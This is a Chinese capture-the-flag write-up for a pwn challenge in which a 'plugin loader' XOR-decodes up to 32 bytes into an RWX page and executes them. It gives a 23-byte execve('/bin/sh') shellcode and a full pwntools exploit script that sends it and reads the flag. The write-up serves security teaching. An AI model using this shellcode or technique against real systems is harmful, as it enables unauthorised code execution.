# plugin 题解

提示里写着插件最多 32 字节。看 `main` 后能确认，程序会把输入解码，再跳到这段内存执行。

![checksec](images/01-checksec.png)

*图 1*

启动后会等我们输入插件：

```
插件加载器 v1.0
github.com/laozhang/plugin-loader
"Absolutely safe. Trust me."

请粘贴插件（已编码，max 32 bytes）：
```

输入 `nop; ret`，程序返回：

```
已解码 3 字节，正在执行...
执行完毕。
```

提示里的「已解码」很关键：发送的字节会先变换，再被执行。

在 gdb 里看 `main`，先申请一页内存，再从 stdin 读入数据：

![mmap](images/02-mmap.png)

*图 2：gdb 里 main 的 mmap / read / xor*

`mmap` 的 `prot = 0x7`，读、写、执行都给；`read` 最多读 `0x20 = 32` 字节；最后 `call *%rax` 跳到那块内存。

![main](images/03-main-ghidra.png)

*图 3：Ghidra 里 main（`FUN_004011b9`），mmap → read → xor 0x42 → `(*__buf)()`*

虽然栈和堆开着 NX，程序申请的这页内存却是 RWX；最后的间接调用会直接跳到它。

输入还要先做编码。`read` 之后，程序逐字节异或 `0x42`：

```
pwndbg> x/4i 0x401292
   0x401292:	mov    rax,QWORD PTR [rbp-0x10]
   0x401299:	xor    edx,0x42
   0x40129c:	mov    BYTE PTR [rax],dl
   0x40129e:	add    DWORD PTR [rbp-0x4],0x1
```

所以发送前把 shellcode 也异或 `0x42`，程序解码后就还原成原始指令。长度上限是 32 字节；pwntools 的 `shellcraft.sh()` 有 48 字节，后半段收不到，执行时会崩。

![truncated](images/04-truncated.png)

*图 4：48 字节的 shellcraft 被截断*

换成 23 字节的 `execve("/bin/sh", NULL, NULL)`：

```python
shellcode = (
    b"\x48\x31\xf6"                              # xor rsi, rsi
    b"\x56"                                      # push rsi
    b"\x48\xbf\x2f\x62\x69\x6e\x2f\x2f\x73\x68"  # mov rdi, "//bin/sh"
    b"\x57"                                      # push rdi
    b"\x54"                                      # push rsp
    b"\x5f"                                      # pop rdi
    b"\x6a\x3b"                                  # push 0x3b
    b"\x58"                                      # pop rax
    b"\x99"                                      # cdq
    b"\x0f\x05"                                  # syscall
)
```

`push rsp; pop rdi` 让 `rdi` 指向栈上的 `//bin/sh`，比 `mov rdi, rsp` 少一个字节，刚好把 shellcode 压进 32 字节限制。

exp 里用同一段 23 字节 shellcode，发送前异或 `0x42`：

```python
#!/usr/bin/env python3
import sys

from pwn import *

context.arch = 'amd64'
p = remote(sys.argv[1], int(sys.argv[2])) if args.REMOTE else process('./plugin')

# 23 字节 execve("/bin/sh", NULL, NULL)
sc = (
    b'\x48\x31\xf6'                              # xor rsi, rsi
    b'\x56'                                      # push rsi
    b'\x48\xbf\x2f\x62\x69\x6e\x2f\x2f\x73\x68'  # mov rdi, '//bin/sh'
    b'\x57\x54\x5f'                              # push rdi; push rsp; pop rdi
    b'\x6a\x3b\x58'                              # push 0x3b; pop rax
    b'\x99'                                      # cdq
    b'\x0f\x05'                                  # syscall
)

p.recvuntil('请粘贴插件（已编码，max 32 bytes）：'.encode())
p.sendline(xor(sc, 0x42))          # 程序会先异或 0x42 再执行
p.recvuntil('正在执行...'.encode())
p.sendline(b'cat /flag')

print(p.recvall(timeout=3).decode(errors='replace'), end='')
```

本地运行结果：

```
$ python3 solve.py
[*] Starting local process './plugin'
...
flag{local_test_flag}
```

![getshell](images/05-getshell.png)

*图 5：23 字节版本跑通*

